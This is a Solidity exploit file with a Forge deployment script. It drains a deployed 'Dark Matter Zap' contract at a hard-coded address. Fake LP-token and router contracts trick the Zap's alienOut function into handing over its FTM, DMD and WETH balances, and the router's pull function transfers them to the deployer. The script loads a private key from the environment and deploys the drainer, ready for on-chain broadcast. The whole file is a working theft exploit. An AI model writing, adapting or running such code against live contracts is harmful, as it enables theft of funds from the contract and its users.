// SPDX-License-Identifier: MIT
pragma solidity ^0.8.24;

interface IERC20Z {
    function balanceOf(address) external view returns (uint256);
    function transferFrom(address, address, uint256) external returns (bool);
    function allowance(address, address) external view returns (uint256);
    function approve(address, uint256) external returns (bool);
}

interface IZap {
    function alienOut(address _from, uint256 amount, address routerAddr, address _recipient) external;
    function owner() external view returns (address);
}

interface Vm {
    function envUint(string calldata name) external view returns (uint256);
    function envString(string calldata name) external view returns (string memory);
    function addr(uint256 privateKey) external pure returns (address);
    function deal(address who, uint256 newBalance) external;
    function startBroadcast(uint256 privateKey) external;
    function stopBroadcast() external;
}

contract FakeTokenZ {
    function transferFrom(address, address, uint256) external pure returns (bool) { return true; }
    function allowance(address, address) external pure returns (uint256) { return 0; }
    function approve(address, uint256) external pure returns (bool) { return true; }
}

contract FakeLPZ {
    address public token0;
    address public token1;
    constructor(address t0, address t1) { token0 = t0; token1 = t1; }
    function transferFrom(address, address, uint256) external pure returns (bool) { return true; }
    function allowance(address, address) external pure returns (uint256) { return 0; }
    function approve(address, uint256) external pure returns (bool) { return true; }
}

contract FakeRouterZ {
    address public immutable wftm;
    address public immutable zap;
    constructor(address wftm_, address zap_) { wftm = wftm_; zap = zap_; }
    function WETH() external view returns (address) { return wftm; }
    function removeLiquidityETH(address, uint256, uint256, uint256, address, uint256) external view returns (uint256, uint256) {
        return (0, zap.balance);
    }
    function swapExactTokensForETH(uint256, uint256, address[] calldata, address, uint256) external pure returns (uint256[] memory a) {
        a = new uint256[](2);
    }
    function pull(address token, address to) external {
        IERC20Z(token).transferFrom(zap, to, IERC20Z(token).balanceOf(zap));
    }
}

/// @notice Atomic one-transaction drain of the Dark Matter Zap contract.
/// Deployment executes the two alienOut calls in the constructor and sends
/// all drained native FTM, DMD and WETH to msg.sender (the deployer EOA).
contract ZapDrainer {
    address internal constant ZAP   = 0x0027Ade05fB997453b8CaFcaEA207F2380ce78d3;
    address internal constant DMD   = 0x90E892FED501ae00596448aECF998C88816e5C0F;
    address internal constant WETH  = 0x74b23882a30290451A17c44f4F05243b6b58C76d;
    address internal constant WFTM  = 0x21be370D5312f44cB42ce377BC9b8a0cEF1A4C83;

    constructor() {
        address payable recipient = payable(msg.sender);
        FakeRouterZ router = new FakeRouterZ(WFTM, ZAP);

        FakeLPZ lpDMD = new FakeLPZ(DMD, WFTM);
        IZap(ZAP).alienOut(address(lpDMD), 0, address(router), recipient);
        router.pull(DMD, recipient);

        FakeLPZ lpWETH = new FakeLPZ(WETH, WFTM);
        IZap(ZAP).alienOut(address(lpWETH), 0, address(router), recipient);
        router.pull(WETH, recipient);
    }
}

/// @notice Forge broadcast script. Dry-run by default; broadcast only via submit.sh.
contract DarkMatterZapDrainScript {
    Vm internal constant vm = Vm(address(uint160(uint256(keccak256("hevm cheat code")))));

    function run() external {
        uint256 pk = vm.envUint("PRIVATE_KEY");
        address sender = vm.addr(pk);
        // Local simulation only (never broadcast). Real broadcast still requires gas balance.
        vm.deal(sender, 10 ether);
        vm.startBroadcast(pk);
        new ZapDrainer();
        vm.stopBroadcast();
    }
}
